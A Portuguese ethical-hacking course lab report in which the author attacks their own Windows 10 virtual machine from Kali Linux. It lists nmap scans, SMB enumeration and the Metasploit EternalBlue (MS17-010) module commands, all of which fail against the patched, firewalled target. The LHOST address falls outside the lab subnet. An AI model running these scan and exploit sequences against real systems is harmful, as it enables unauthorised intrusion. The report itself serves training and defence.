# Laboratório de Hacking Ético: Kali Linux vs Windows 10

Caso prático do **Curso de Cibersegurança da Master.D** (fevereiro de 2026), feito num laboratório isolado em máquinas virtuais.

> Todos os testes foram feitos apenas nas minhas próprias máquinas virtuais, dentro de um âmbito definido por escrito.

## 1. Preparação do laboratório

| Máquina | Função | IP |
|---|---|---|
| Kali Linux | Atacante | 192.168.10.11 |
| Windows 10 | Alvo | 192.168.10.15 |

- Virtualização: **Oracle VirtualBox**, placas de rede em modo *bridged*.
- Configuração dos endereços IP na mesma sub-rede (`ip addr`, `ip route` no Kali e `ipconfig` no Windows).
- Teste de conectividade com `ping` e confirmação do tráfego ICMP com `tcpdump`:

```bash
ip a
ip route
sudo tcpdump -i eth0 icmp
```

## 2. Definição do âmbito

Antes de qualquer teste, registei as regras de atuação num ficheiro:

```bash
echo "Rede: 192.168.10.0/24" > escopo.txt
echo "Exclusões: 192.168.10.1 (gateway)" >> escopo.txt
echo "Horário: 23:14-24h" >> escopo.txt
cat escopo.txt
```

## 3. Reconhecimento e scan

```bash
nmap -sn 192.168.10.0/24          # descoberta de hosts ativos
nmap -sS 192.168.10.15            # SYN scan
nmap -sS -sV -p- 192.168.10.15    # todas as portas + versões dos serviços
nmap -sC 192.168.10.15            # scripts padrão do Nmap
```

**Resultado:** o host respondia, mas **as 1000 portas analisadas estavam filtradas**. A firewall do Windows bloqueava as ligações.

## 4. Enumeração e pesquisa de vulnerabilidades

```bash
enum4linux 192.168.10.15          # enumeração SMB/NetBIOS
searchsploit apache 2.4           # pesquisa na Exploit-DB
sublist3r -d microsoft.com        # enumeração de subdomínios (teste da ferramenta)
```

O `enum4linux` não conseguiu obter informação: sem resposta NetBIOS e sem sessões nulas permitidas.

## 5. Tentativa de exploração: MS17-010 (EternalBlue)

```text
msfconsole
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.10.15
set LHOST 192.168.1.111
check
exploit
```

**Resultado:** `The target is not vulnerable`. A ligação à porta 445 expirou (*timeout*) e não foi criada nenhuma sessão.

## 6. Conclusões

- O Windows 10 atualizado e com a **firewall ativa** resistiu a todas as fases: sem portas visíveis, sem enumeração SMB e sem sucesso no EternalBlue.
- Esta é a prova prática de que o *hardening* básico (sistema atualizado e firewall ativa) trava ataques conhecidos.
- Seguir uma metodologia por fases (âmbito → descoberta → scan → enumeração → exploração) ajuda a perceber **porque** um ataque falha, e não só se falha.
- Do ponto de vista defensivo, um scan `-p-` e as tentativas de ligação SMB deixam um rasto que um SOC deve conseguir detetar.

## Ferramentas

VirtualBox · Kali Linux · Windows 10 · tcpdump · Nmap 7.95 · enum4linux · searchsploit · Sublist3r · Metasploit Framework 6.4
